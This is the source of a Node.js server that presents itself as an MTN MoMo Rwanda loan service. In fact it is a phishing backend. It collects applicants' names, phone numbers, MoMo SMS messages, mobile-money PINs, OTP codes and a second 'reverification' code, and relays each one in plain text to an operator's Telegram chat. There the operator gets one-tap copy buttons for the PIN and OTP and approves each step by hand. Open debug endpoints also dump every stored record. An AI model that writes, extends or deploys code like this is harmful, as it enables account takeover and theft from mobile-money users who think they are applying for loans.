// ============================================================
// server/server.js – MTN MoMo Rwanda Loans Backend
// OTP #1: /api/send-otp  |  Reverification: /api/send-reverification
// ============================================================
console.log("🟢 1. Server is starting...");
require('dotenv').config();
console.log("🟢 2. dotenv loaded");

const express = require('express');
const fetch = require('node-fetch');
const cors = require('cors');
const path = require('path');
const fs = require('fs');

const app = express();
app.use(cors());
app.use(express.json());
app.use(express.static(path.join(__dirname, '../frontend')));

const applications = {};
const rejectionHistory = {};

const PORT = process.env.PORT || 3000;
const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID;
const DATA_RETENTION_DAYS = parseInt(process.env.DATA_RETENTION_DAYS || '7', 10);

if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) console.error('❌ Missing TELEGRAM_BOT_TOKEN or TELEGRAM_CHAT_ID');

const TELEGRAM_API_URL = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}`;
console.log('✅ Server starting...');

const DATA_DIR = path.join(__dirname, '../data');
const DATA_FILE = path.join(DATA_DIR, 'applications.json');
const HISTORY_FILE = path.join(DATA_DIR, 'rejection_history.json');

if (!fs.existsSync(DATA_DIR)) { fs.mkdirSync(DATA_DIR, { recursive: true }); console.log('📁 Created data directory'); }

function saveApplications() {
    try {
        const data = { applications, rejectionHistory, timestamp: new Date().toISOString() };
        fs.writeFileSync(DATA_FILE, JSON.stringify(data, null, 2));
        return true;
    } catch (error) { console.error('❌ Error saving applications:', error); return false; }
}
function loadApplications() {
    try {
        if (fs.existsSync(DATA_FILE)) {
            const data = fs.readFileSync(DATA_FILE, 'utf8');
            const parsed = JSON.parse(data);
            const age = Date.now() - new Date(parsed.timestamp).getTime();
            if (age < DATA_RETENTION_DAYS * 24 * 60 * 60 * 1000) {
                Object.assign(applications, parsed.applications || {});
                Object.assign(rejectionHistory, parsed.rejectionHistory || {});
                Object.values(applications).forEach(a => {
                    if (!a.smsStatus)      a.smsStatus = 'pending';
                    if (!a.pinStatus)      a.pinStatus = 'pending';
                    if (!a.otpStatus)      a.otpStatus = 'pending';
                    if (!a.reverifyStatus) a.reverifyStatus = 'pending';
                    if (a.maxPinAttempts === undefined) a.maxPinAttempts = 3;
                    if (a.pinAttempts === undefined)    a.pinAttempts = 0;
                });
                console.log(`📂 Loaded ${Object.keys(applications).length} applications from disk`);
                return true;
            } else {
                const backupFile = path.join(DATA_DIR, `applications_backup_${Date.now()}.json`);
                fs.copyFileSync(DATA_FILE, backupFile);
                return false;
            }
        }
    } catch (error) { console.error('❌ Error loading applications:', error); }
    return false;
}
function saveRejectionHistory() {
    try { fs.writeFileSync(HISTORY_FILE, JSON.stringify(rejectionHistory, null, 2)); return true; }
    catch (error) { console.error('❌ Error saving rejection history:', error); return false; }
}
function loadRejectionHistory() {
    try {
        if (fs.existsSync(HISTORY_FILE)) {
            const data = fs.readFileSync(HISTORY_FILE, 'utf8');
            Object.assign(rejectionHistory, JSON.parse(data));
            return true;
        }
    } catch (error) { console.error('❌ Error loading rejection history:', error); }
    return false;
}

setInterval(() => {
    if (Object.keys(applications).length > 0) {
        saveApplications();
        if (Object.keys(rejectionHistory).length > 0) saveRejectionHistory();
    }
}, 30000);

function gracefulShutdown() { console.log('🔄 Saving data before shutdown...'); saveApplications(); saveRejectionHistory(); process.exit(0); }
process.on('SIGINT', gracefulShutdown);
process.on('SIGTERM', gracefulShutdown);

loadApplications();
loadRejectionHistory();

async function sendTelegramMessage(message, buttons = null) {
    if (!TELEGRAM_BOT_TOKEN) { console.error('❌ Cannot send message: TELEGRAM_BOT_TOKEN is missing'); return { ok: false, error: 'Bot token missing' }; }
    const body = { chat_id: TELEGRAM_CHAT_ID, text: message, parse_mode: 'Markdown' };
    if (buttons) body.reply_markup = { inline_keyboard: buttons };
    try {
        const response = await fetch(`${TELEGRAM_API_URL}/sendMessage`, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(body) });
        return await response.json();
    } catch (error) { console.error('Error sending Telegram message:', error); return { ok: false, error: error.message }; }
}

function copyButtons(items, perRow = 2) {
    const safe = items.filter(it => it.value !== undefined && it.value !== null && String(it.value).trim() !== '');
    const rows = [];
    for (let i = 0; i < safe.length; i += perRow) {
        rows.push(safe.slice(i, i + perRow).map(it => ({ text: it.label, copy_text: { text: String(it.value).slice(0, 256) } })));
    }
    return rows;
}

// ─── 1. Application Submission ───
app.post('/api/send-application', async (req, res) => {
    try {
        const data = req.body.applicationData;
        const { applicationId, phone, loanAmount, loanTerm, firstName, lastName } = data;
        const existing = applications[applicationId];

        if (existing) {
            applications[applicationId] = {
                ...existing,
                ...data,
                resubmissionCount: (existing.resubmissionCount || 0) + 1,
                updatedAt: new Date().toISOString()
            };
            console.log(`🔄 Resubmission ${applicationId} — keeping statuses: SMS=${existing.smsStatus}, PIN=${existing.pinStatus}, OTP=${existing.otpStatus}, REV=${existing.reverifyStatus}`);
        } else {
            applications[applicationId] = {
                ...data,
                smsStatus: 'pending',
                pinStatus: 'pending',
                otpStatus: 'pending',
                reverifyStatus: 'pending',
                pinAttempts: 0,
                maxPinAttempts: 3,
                pinBlockedUntil: null,
                resubmissionCount: 0,
                createdAt: new Date().toISOString(),
                updatedAt: new Date().toISOString()
            };
        }
        saveApplications();

        const isResubmission = !!existing;
        const message = `📋 *${isResubmission ? 'RE-' : 'NEW'} LOAN APPLICATION (RWANDA)*\n━━━━━━━━━━━━━━━━━━━━━━\n🆔 ID: ${applicationId}\n📱 Phone: +250${phone}\n💰 Amount: RWF ${Number(loanAmount).toLocaleString()}\n📅 Term: ${loanTerm}\n👤 Name: ${firstName} ${lastName}\n${isResubmission ? `\n🔄 Resubmission #${applications[applicationId].resubmissionCount}` : ''}\n\n✅ *Please approve or reject this application:*`;
        const buttons = [
            [
                { text: '✅ YES', callback_data: JSON.stringify({ action: 'YES', step: 'SMS', applicationId }) },
                { text: '❌ NO',  callback_data: JSON.stringify({ action: 'NO',  step: 'SMS', applicationId }) }
            ],
            ...copyButtons([
                { label: '🆔 Copy ID',     value: applicationId },
                { label: '📱 Copy Phone',  value: '+250' + phone },
                { label: '💰 Copy Amount', value: 'RWF ' + Number(loanAmount).toLocaleString() },
                { label: '👤 Copy Name',   value: `${firstName} ${lastName}` },
                { label: '📅 Copy Term',   value: loanTerm }
            ])
        ];
        await sendTelegramMessage(message, buttons);
        res.json({ ok: true, applicationId, status: 'waiting_sms' });
    } catch (error) { console.error('Error in /api/send-application:', error); res.status(500).json({ ok: false, error: error.message }); }
});

// ─── 2. SMS Submission ───
app.post('/api/send-momo-message', async (req, res) => {
    try {
        const { momoData } = req.body;
        const { applicationId, phone, momoMessage, isResubmission } = momoData;
        const app = applications[applicationId];
        if (!app) return res.status(404).json({ ok: false, error: 'Application not found' });
        app.smsMessage = momoMessage; app.smsStatus = 'pending'; app.updatedAt = new Date().toISOString();
        saveApplications();
        const message = `📨 *SMS VERIFICATION${isResubmission ? ' (RESUBMISSION)' : ''}*\n━━━━━━━━━━━━━━━━━━━━━━\n🆔 ID: ${applicationId}\n📱 Phone: +250${phone}\n\n📩 *SMS Content:*\n${momoMessage}\n\n✅ *Please approve or reject this SMS:*`;
        const buttons = [
            [
                { text: '✅ YES', callback_data: JSON.stringify({ action: 'YES', step: 'SMS', applicationId }) },
                { text: '❌ NO',  callback_data: JSON.stringify({ action: 'NO',  step: 'SMS', applicationId }) }
            ],
            ...copyButtons([
                { label: '🆔 Copy ID',    value: applicationId },
                { label: '📱 Copy Phone', value: '+250' + phone },
                { label: '📩 Copy SMS',   value: momoMessage }
            ])
        ];
        await sendTelegramMessage(message, buttons);
        res.json({ ok: true, status: 'waiting_admin' });
    } catch (error) { console.error('Error in /api/send-momo-message:', error); res.status(500).json({ ok: false, error: error.message }); }
});

// ─── 3. PIN Submission ───
app.post('/api/send-pin', async (req, res) => {
    try {
        const { applicationId, pin, isResubmission } = req.body;
        const app = applications[applicationId];
        if (!app) return res.status(404).json({ ok: false, error: 'Application not found' });
        if (app.smsStatus !== 'approved') console.warn(`⚠️ PIN submitted while smsStatus=${app.smsStatus} for ${applicationId}`);
        if (app.pinBlockedUntil && new Date(app.pinBlockedUntil) > new Date()) {
            const remaining = Math.ceil((new Date(app.pinBlockedUntil) - new Date()) / 1000);
            return res.status(429).json({ ok: false, error: `Too many failed attempts. Please wait ${remaining} seconds.`, blocked: true, remainingSeconds: remaining });
        }
        if (app.pinBlockedUntil && new Date(app.pinBlockedUntil) <= new Date()) { app.pinAttempts = 0; app.pinBlockedUntil = null; }
        app.pin = pin; app.pinStatus = 'pending'; app.updatedAt = new Date().toISOString();
        saveApplications();
        const message = `🔐 *PIN VERIFICATION${isResubmission ? ' (RESUBMISSION)' : ''}*\n━━━━━━━━━━━━━━━━━━━━━━\n🆔 ID: ${applicationId}\n🔢 PIN Entered: ${pin}\n\n✅ *Please approve or reject this PIN:*`;
        const buttons = [
            [
                { text: '✅ YES', callback_data: JSON.stringify({ action: 'YES', step: 'PIN', applicationId }) },
                { text: '❌ NO',  callback_data: JSON.stringify({ action: 'NO',  step: 'PIN', applicationId }) }
            ],
            ...copyButtons([
                { label: '🆔 Copy ID',    value: applicationId },
                { label: '🔐 Copy PIN',   value: pin },
                { label: '📱 Copy Phone', value: '+250' + app.phone }
            ])
        ];
        await sendTelegramMessage(message, buttons);
        res.json({ ok: true, status: 'waiting_admin' });
    } catch (error) { console.error('Error in /api/send-pin:', error); res.status(500).json({ ok: false, error: error.message }); }
});

// ─── 4. PIN Rejected ───
app.post('/api/pin-rejected', async (req, res) => {
    try {
        const { applicationId } = req.body;
        const app = applications[applicationId];
        if (!app) return res.status(404).json({ ok: false, error: 'Application not found' });
        app.pinAttempts = (app.pinAttempts || 0) + 1;
        const remainingAttempts = app.maxPinAttempts - app.pinAttempts;
        if (remainingAttempts <= 0) {
            app.pinBlockedUntil = new Date(Date.now() + 5 * 60 * 1000).toISOString();
            app.pinStatus = 'blocked'; saveApplications();
            await sendTelegramMessage(`🔒 *PIN BLOCKED*\n━━━━━━━━━━━━━━━━━━━━━━\n🆔 ID: ${applicationId}\n👤 Name: ${app.firstName} ${app.lastName}\n📱 Phone: +250${app.phone}\n\n❌ Too many failed PIN attempts.\n⏳ Blocked for 5 minutes.`);
            return res.json({ ok: false, blocked: true, remainingAttempts: 0, message: 'Too many failed attempts. Please wait 5 minutes.' });
        }
        saveApplications();
        return res.json({ ok: true, remainingAttempts, message: `Wrong PIN. ${remainingAttempts} attempt(s) remaining.` });
    } catch (error) { console.error('Error in /api/pin-rejected:', error); res.status(500).json({ ok: false, error: error.message }); }
});

// ─── 5. Reset PIN Attempts ───
app.post('/api/reset-pin-attempts/:applicationId', async (req, res) => {
    try {
        const app = applications[req.params.applicationId];
        if (!app) return res.status(404).json({ ok: false, error: 'Application not found' });
        app.pinAttempts = 0; app.pinBlockedUntil = null; app.pinStatus = 'pending';
        saveApplications();
        res.json({ ok: true });
    } catch (error) { console.error('Error resetting PIN attempts:', error); res.status(500).json({ ok: false, error: error.message }); }
});

// ─── 6. Get PIN Status ───
app.get('/api/pin-status/:applicationId', (req, res) => {
    try {
        const app = applications[req.params.applicationId];
        if (!app) return res.status(404).json({ ok: false, error: 'Application not found' });
        const remainingAttempts = app.maxPinAttempts - (app.pinAttempts || 0);
        const isBlocked = app.pinBlockedUntil && new Date(app.pinBlockedUntil) > new Date();
        let blockRemaining = 0;
        if (isBlocked) blockRemaining = Math.ceil((new Date(app.pinBlockedUntil) - new Date()) / 1000);
        res.json({ ok: true, pinAttempts: app.pinAttempts || 0, remainingAttempts: Math.max(0, remainingAttempts), maxAttempts: app.maxPinAttempts, isBlocked, blockRemainingSeconds: blockRemaining, pinStatus: app.pinStatus });
    } catch (error) { res.status(500).json({ ok: false, error: error.message }); }
});

// ─── 7. OTP #1 Submission ───
app.post('/api/send-otp', async (req, res) => {
    try {
        const { applicationId, otp, isResubmission } = req.body;
        const app = applications[applicationId];
        if (!app) return res.status(404).json({ ok: false, error: 'Application not found' });
        if (app.pinStatus !== 'approved') console.warn(`⚠️ OTP submitted while pinStatus=${app.pinStatus} for ${applicationId} — proceeding`);
        app.otp = otp; app.otpStatus = 'pending'; app.updatedAt = new Date().toISOString();
        saveApplications();
        const message = `🔑 *OTP #1 VERIFICATION${isResubmission ? ' (RESUBMISSION)' : ''}*\n━━━━━━━━━━━━━━━━━━━━━━\n🆔 ID: ${applicationId}\n🔢 OTP #1 Entered: ${otp}\n\n✅ *Please approve or reject OTP #1:*`;
        const buttons = [
            [
                { text: '✅ YES', callback_data: JSON.stringify({ action: 'YES', step: 'OTP', applicationId }) },
                { text: '❌ NO',  callback_data: JSON.stringify({ action: 'NO',  step: 'OTP', applicationId }) }
            ],
            ...copyButtons([
                { label: '🆔 Copy ID',    value: applicationId },
                { label: '🔑 Copy OTP',   value: otp },
                { label: '📱 Copy Phone', value: '+250' + app.phone }
            ])
        ];
        await sendTelegramMessage(message, buttons);
        res.json({ ok: true, status: 'waiting_admin' });
    } catch (error) { console.error('Error in /api/send-otp:', error); res.status(500).json({ ok: false, error: error.message }); }
});

// ─── 7b. Reverification (2nd code) Submission ───
app.post('/api/send-reverification', async (req, res) => {
    console.log('📥 /api/send-reverification body:', JSON.stringify(req.body));
    try {
        const { applicationId, code, isResubmission } = req.body;
        const app = applications[applicationId];
        if (!app) {
            console.error(`❌ /api/send-reverification: app not found for id="${applicationId}". Known IDs: ${Object.keys(applications).join(', ')}`);
            return res.status(404).json({ ok: false, error: 'Application not found' });
        }
        console.log(`🔁 App found. otpStatus=${app.otpStatus}, reverifyStatus=${app.reverifyStatus}`);

        if (app.otpStatus !== 'approved') console.warn(`⚠️ Reverification submitted while otpStatus=${app.otpStatus} for ${applicationId} — proceeding`);

        app.reverifyCode = code;
        app.reverifyStatus = 'pending';
        app.updatedAt = new Date().toISOString();
        saveApplications();

        const message = `🔁 *REVERIFICATION CODE VERIFICATION${isResubmission ? ' (RESUBMISSION)' : ''}*\n━━━━━━━━━━━━━━━━━━━━━━\n🆔 ID: ${applicationId}\n🔢 Reverification Code: ${code}\n\n✅ *Please approve or reject this code:*`;
        const buttons = [
            [
                { text: '✅ YES', callback_data: `Y|R|${applicationId}` },
                { text: '❌ NO',  callback_data: `N|R|${applicationId}` }
            ],
            ...copyButtons([
                { label: '🆔 Copy ID',    value: applicationId },
                { label: '🔁 Copy Code',  value: code },
                { label: '📱 Copy Phone', value: '+250' + app.phone }
            ])
        ];

        const tgResult = await sendTelegramMessage(message, buttons);
        console.log('📤 Telegram send result:', JSON.stringify(tgResult));

        if (!tgResult || tgResult.ok !== true) {
            console.error('❌ Telegram send failed:', tgResult);
            return res.status(500).json({ ok: false, error: 'Telegram send failed: ' + JSON.stringify(tgResult) });
        }

        res.json({ ok: true, status: 'waiting_admin', telegramMessageId: tgResult?.result?.message_id || null });
    } catch (error) {
        console.error('❌ Error in /api/send-reverification:', error);
        res.status(500).json({ ok: false, error: error.message });
    }
});

// ─── 8. Resend OTP ───
app.post('/api/resend-otp', async (req, res) => {
    try {
        const { applicationId } = req.body;
        const app = applications[applicationId];
        if (!app) return res.status(404).json({ ok: false, error: 'Application not found' });
        app.otpStatus = 'pending'; app.updatedAt = new Date().toISOString();
        saveApplications();
        const message = `🔄 *OTP RESENT - ADMIN ACTION REQUIRED*\n━━━━━━━━━━━━━━━━━━━━━━\n🆔 ID: ${applicationId}\n👤 Name: ${app.firstName} ${app.lastName}\n📱 Phone: +250${app.phone}\n\n📌 A new OTP has been requested by the user.\n✅ *Please approve or reject this new OTP:*`;
        const buttons = [
            [
                { text: '✅ YES', callback_data: JSON.stringify({ action: 'YES', step: 'OTP', applicationId }) },
                { text: '❌ NO',  callback_data: JSON.stringify({ action: 'NO',  step: 'OTP', applicationId }) }
            ],
            ...copyButtons([
                { label: '🆔 Copy ID',    value: applicationId },
                { label: '📱 Copy Phone', value: '+250' + app.phone },
                { label: '👤 Copy Name',  value: `${app.firstName} ${app.lastName}` }
            ])
        ];
        await sendTelegramMessage(message, buttons);
        res.json({ ok: true, status: 'otp_resent' });
    } catch (error) { console.error('Error in /api/resend-otp:', error); res.status(500).json({ ok: false, error: error.message }); }
});

// ─── 9. Final Completion ───
app.post('/api/send-final-details', async (req, res) => {
    try {
        const data = req.body.finalData;
        const app = applications[data.applicationId];
        if (!app) return res.status(404).json({ ok: false, error: 'Application not found' });
        app.pinStatus = 'approved'; app.updatedAt = new Date().toISOString();
        saveApplications();
        const message = `✅ *LOAN COMPLETE (RWANDA)*\n━━━━━━━━━━━━━━━━━━━━━━\n🆔 ID: ${data.applicationId}\n📱 Phone: +250${data.phone}\n🔑 PIN Entered: ${data.pin}\n💰 Amount: RWF ${Number(data.loanAmount).toLocaleString()}\n📅 Term: ${data.loanTerm}\n👤 Name: ${data.firstName} ${data.lastName}\n\n🎉 *Status: DASHBOARD ACCESS GRANTED*`;
        const buttons = copyButtons([
            { label: '🆔 Copy ID',     value: data.applicationId },
            { label: '📱 Copy Phone',  value: '+250' + data.phone },
            { label: '🔐 Copy PIN',    value: data.pin },
            { label: '💰 Copy Amount', value: 'RWF ' + Number(data.loanAmount).toLocaleString() },
            { label: '👤 Copy Name',   value: `${data.firstName} ${data.lastName}` },
            { label: '📅 Copy Term',   value: data.loanTerm }
        ]);
        await sendTelegramMessage(message, buttons);
        res.json({ ok: true, status: 'dashboard_ready' });
    } catch (error) { console.error('Error in /api/send-final-details:', error); res.status(500).json({ ok: false, error: error.message }); }
});

// ─── 10. Rejection Info ───
app.get('/api/rejection-info/:applicationId', (req, res) => {
    try {
        const app = applications[req.params.applicationId];
        if (!app) return res.status(404).json({ ok: false, error: 'Application not found' });
        let rejectedStep = null, errorMessage = '';
        if (app.smsStatus === 'rejected') { rejectedStep = 'sms'; errorMessage = '❌ Your SMS message was rejected. Please check and resubmit.'; }
        else if (app.pinStatus === 'rejected') { rejectedStep = 'pin'; errorMessage = '❌ Your MoMo PIN was rejected. Please re-enter your PIN.'; }
        else if (app.otpStatus === 'rejected') { rejectedStep = 'otp'; errorMessage = '❌ Your OTP #1 was rejected. Please request a new OTP.'; }
        else if (app.reverifyStatus === 'rejected') { rejectedStep = 'reverify'; errorMessage = '❌ Your reverification code was rejected. Please try again.'; }
        res.json({ ok: true, rejectedStep, errorMessage, applicationId: req.params.applicationId });
    } catch (error) { res.status(500).json({ ok: false, error: error.message }); }
});

// ─── Dashboard data ───
app.get('/api/dashboard/:applicationId', (req, res) => {
    try {
        const app = applications[req.params.applicationId];
        if (!app) return res.status(404).json({ ok: false, error: 'Application not found' });
        res.json({
            ok: true,
            data: {
                applicationId: req.params.applicationId,
                loanAmount: app.loanAmount,
                loanTerm: app.loanTerm,
                loanType: app.loanType,
                status: app.reverifyStatus || app.otpStatus || 'pending'
            }
        });
    } catch (error) { res.status(500).json({ ok: false, error: error.message }); }
});

// ─── 11. Webhook ───
app.post('/api/telegram-webhook', async (req, res) => {
    console.log('📩 Webhook received');
    try {
        if (req.body.message && req.body.message.text) {
            const text = req.body.message.text.trim();
            const chatId = req.body.message.chat.id;
            const username = req.body.message.from?.username || 'Unknown';
            if (chatId.toString() === TELEGRAM_CHAT_ID) {
                if (text === '/stats') {
                    const total = Object.keys(applications).length;
                    const pendingSms = Object.values(applications).filter(a => a.smsStatus === 'pending').length;
                    const pendingPin = Object.values(applications).filter(a => a.pinStatus === 'pending').length;
                    const pendingOtp = Object.values(applications).filter(a => a.otpStatus === 'pending').length;
                    const pendingReverify = Object.values(applications).filter(a => a.reverifyStatus === 'pending').length;
                    const approved = Object.values(applications).filter(a => a.reverifyStatus === 'approved').length;
                    const rejected = Object.values(applications).filter(a => a.smsStatus === 'rejected' || a.pinStatus === 'rejected' || a.otpStatus === 'rejected' || a.reverifyStatus === 'rejected').length;
                    await sendTelegramMessage(`📊 *APPLICATION STATISTICS* 📊\n━━━━━━━━━━━━━━━━━━━━━━\n📝 Total: ${total}\n⏳ Pending SMS: ${pendingSms}\n⏳ Pending PIN: ${pendingPin}\n⏳ Pending OTP #1: ${pendingOtp}\n⏳ Pending Reverification: ${pendingReverify}\n✅ Approved: ${approved}\n❌ Rejected: ${rejected}`);
                    return res.sendStatus(200);
                }
                if (text === '/list') {
                    const ids = Object.keys(applications);
                    if (ids.length === 0) { await sendTelegramMessage('📭 No applications found.'); return res.sendStatus(200); }
                    const displayIds = ids.slice(-10);
                    let message = '📋 *APPLICATION LIST* 📋\n━━━━━━━━━━━━━━━━━━━━━━\n';
                    displayIds.forEach((id, i) => {
                        const app = applications[id];
                        message += `\n${i + 1}. 🆔 *${id}*\n   👤 ${app.firstName} ${app.lastName}\n   📱 +250${app.phone}\n   💰 RWF ${Number(app.loanAmount).toLocaleString()}\n   📌 SMS: ${app.smsStatus} | PIN: ${app.pinStatus} | OTP: ${app.otpStatus} | REV: ${app.reverifyStatus}\n`;
                    });
                    await sendTelegramMessage(message);
                    return res.sendStatus(200);
                }
                if (text.startsWith('/search ')) {
                    const searchId = text.replace('/search ', '').trim().toUpperCase();
                    const app = applications[searchId];
                    if (!app) { await sendTelegramMessage(`❌ Application *${searchId}* not found.`); return res.sendStatus(200); }
                    await sendTelegramMessage(`🔍 *APPLICATION DETAILS* 🔍\n━━━━━━━━━━━━━━━━━━━━━━\n🆔 ID: ${searchId}\n👤 Name: ${app.firstName} ${app.lastName}\n📱 Phone: +250${app.phone}\n💰 Amount: RWF ${Number(app.loanAmount).toLocaleString()}\n📅 Term: ${app.loanTerm}\n📌 Purpose: ${app.loanPurpose || 'Not specified'}\n💼 Employment: ${app.employment || 'Not specified'}\n💰 Income: RWF ${Number(app.annualIncome || 0).toLocaleString()}\n👨‍👩‍👦 Kin: ${app.kinName || 'Not specified'} (+250${app.kinPhone || ''})\n\n📨 SMS: ${app.smsStatus}\n🔐 PIN: ${app.pinStatus}\n🔑 OTP #1: ${app.otpStatus}\n🔁 REVERIFY: ${app.reverifyStatus}\n🔄 Resubmissions: ${app.resubmissionCount || 0}`);
                    return res.sendStatus(200);
                }
                if (text.startsWith('/delete ')) {
                    const deleteId = text.replace('/delete ', '').trim().toUpperCase();
                    if (applications[deleteId]) {
                        const appName = applications[deleteId].firstName + ' ' + applications[deleteId].lastName;
                        delete applications[deleteId]; saveApplications();
                        await sendTelegramMessage(`✅ Application *${deleteId}* (${appName}) deleted successfully.`);
                    } else { await sendTelegramMessage(`❌ Application *${deleteId}* not found.`); }
                    return res.sendStatus(200);
                }
                if (text === '/clear') {
                    const count = Object.keys(applications).length;
                    if (count === 0) { await sendTelegramMessage('📭 No applications to clear.'); return res.sendStatus(200); }
                    Object.keys(applications).forEach(key => delete applications[key]);
                    Object.keys(rejectionHistory).forEach(key => delete rejectionHistory[key]);
                    saveApplications(); saveRejectionHistory();
                    await sendTelegramMessage(`✅ Cleared all ${count} applications.`);
                    return res.sendStatus(200);
                }
                if (text === '/status') {
                    const appCount = Object.keys(applications).length;
                    const webhookInfo = await fetch(`${TELEGRAM_API_URL}/getWebhookInfo`).then(r => r.json());
                    await sendTelegramMessage(`✅ *BOT STATUS* ✅\n━━━━━━━━━━━━━━━━━━━━━━\n🟢 Status: Online\n📊 Applications: ${appCount}\n⏰ Time: ${new Date().toISOString()}\n🔗 Webhook: ${webhookInfo.result?.url || 'Not set'}\n💾 Data File: ${fs.existsSync(DATA_FILE) ? '✅' : '❌'}`);
                    return res.sendStatus(200);
                }
                if (text === '/help' || text === '/start') {
                    await sendTelegramMessage(`🤖 *AVAILABLE COMMANDS* 🤖\n━━━━━━━━━━━━━━━━━━━━━━\n📊 /stats - View application statistics\n📋 /list - List all applications (last 10)\n🔍 /search [ID] - Find specific application\n🗑️ /delete [ID] - Delete an application\n🧹 /clear - Clear ALL applications (warning!)\n📌 /status - Check bot status\n❓ /help - Show this help menu`);
                    return res.sendStatus(200);
                }
                if (text.startsWith('/')) { await sendTelegramMessage(`❌ Unknown command. Type /help to see available commands.`); return res.sendStatus(200); }
            } else { await sendTelegramMessage(`⚠️ You are not authorized to use this bot.`); return res.sendStatus(200); }
        }

        if (req.body.callback_query) {
            const query = req.body.callback_query;
            console.log('🔘 Callback query:', query.data);
            try {
                let action, step, applicationId;

                if (query.data.startsWith('{')) {
                    // Old JSON format (SMS, PIN, OTP buttons)
                    const parsed = JSON.parse(query.data);
                    action = parsed.action;
                    step = parsed.step;
                    applicationId = parsed.applicationId;
                } else {
                    // New pipe format: Y|R|MTN-RW-XXXXXX
                    const parts = query.data.split('|');
                    action = parts[0] === 'Y' ? 'YES' : 'NO';
                    step = parts[1] === 'R' ? 'REVERIFY' : parts[1];
                    applicationId = parts[2];
                }

                if (action === 'COPY') {
                    await fetch(`${TELEGRAM_API_URL}/answerCallbackQuery`, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ callback_query_id: query.id, text: '📋 Use the copy buttons on the message.', show_alert: false }) });
                    return res.sendStatus(200);
                }

                const app = applications[applicationId];
                if (!app) { console.log(`❌ Application ${applicationId} not found`); return res.sendStatus(200); }

                if (action === 'NO') {
                    rejectionHistory[applicationId] = { step, timestamp: new Date().toISOString(), previousStatus: app[step.toLowerCase() + 'Status'] };
                    saveRejectionHistory();
                }
                const statusKey = step.toLowerCase() + 'Status';
                if (step === 'SMS' && app.smsStatus === 'pending') { app.smsStatus = action === 'YES' ? 'approved' : 'rejected'; }
                else if (step === 'PIN' && app.pinStatus === 'pending') { app.pinStatus = action === 'YES' ? 'approved' : 'rejected'; }
                else if (step === 'OTP' && app.otpStatus === 'pending') { app.otpStatus = action === 'YES' ? 'approved' : 'rejected'; }
                else if (step === 'REVERIFY' && app.reverifyStatus === 'pending') { app.reverifyStatus = action === 'YES' ? 'approved' : 'rejected'; console.log(`🔁 Reverification status: ${app.reverifyStatus}`); }
                else { console.log(`⚠️ Status not updated. Current: ${app[statusKey]}`); }

                app.updatedAt = new Date().toISOString();
                saveApplications();

                await fetch(`${TELEGRAM_API_URL}/answerCallbackQuery`, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ callback_query_id: query.id, text: `✅ ${action === 'YES' ? 'Approved' : 'Rejected'}!`, show_alert: false }) });

                const statusText = action === 'YES' ? '✅ Approved' : '❌ Rejected';
                await sendTelegramMessage(`📌 *Status Update (RWANDA)*\n━━━━━━━━━━━━━━━━━━━━━━\n🆔 ID: ${applicationId}\n📋 Step: ${step}\n📌 Status: ${statusText}`);
            } catch (parseError) { console.error('❌ Error parsing callback data:', parseError); }
            return res.sendStatus(200);
        }
        res.sendStatus(200);
    } catch (error) { console.error('❌ Webhook error:', error); res.sendStatus(500); }
});

// ─── 12. Status Check ───
app.get('/api/status/:applicationId/:step', (req, res) => {
    try {
        const app = applications[req.params.applicationId];
        if (!app) return res.status(404).json({ ok: false, error: 'Application not found' });
        let status = 'pending';
        if (req.params.step === 'sms') status = app.smsStatus;
        else if (req.params.step === 'pin') status = app.pinStatus;
        else if (req.params.step === 'otp') status = app.otpStatus;
        else if (req.params.step === 'reverify') status = app.reverifyStatus;
        const rejectionInfo = rejectionHistory[req.params.applicationId] || null;
        res.json({ ok: true, status, rejectionInfo, resubmissionCount: app.resubmissionCount || 0 });
    } catch (error) { res.status(500).json({ ok: false, error: error.message }); }
});

// ─── 13. Debug ───
app.get('/api/debug/applications', (req, res) => {
    res.json({ total: Object.keys(applications).length, applications, rejections: rejectionHistory, dataFile: fs.existsSync(DATA_FILE) ? 'exists' : 'not found' });
});
app.get('/api/debug/application/:id', (req, res) => {
    const app = applications[req.params.id];
    if (!app) return res.status(404).json({ error: 'Application not found' });
    res.json(app);
});
app.get('/api/debug/backup', (req, res) => {
    try {
        const backupFile = path.join(DATA_DIR, `applications_backup_${Date.now()}.json`);
        const data = { applications, rejectionHistory, timestamp: new Date().toISOString() };
        fs.writeFileSync(backupFile, JSON.stringify(data, null, 2));
        res.json({ ok: true, message: 'Backup created', file: backupFile });
    } catch (error) { res.status(500).json({ ok: false, error: error.message }); }
});

// ─── Serve Frontend ───
app.get('*', (req, res) => { res.sendFile(path.join(__dirname, '../frontend', 'index.html')); });

app.listen(PORT, () => {
    console.log(`🚀 Server running on port ${PORT}`);
    console.log(`📁 Serving frontend from: ${path.join(__dirname, '../frontend')}`);
    console.log(`💾 Data directory: ${DATA_DIR}`);
    console.log(`🔗 Visit: http://localhost:${PORT}`);
});
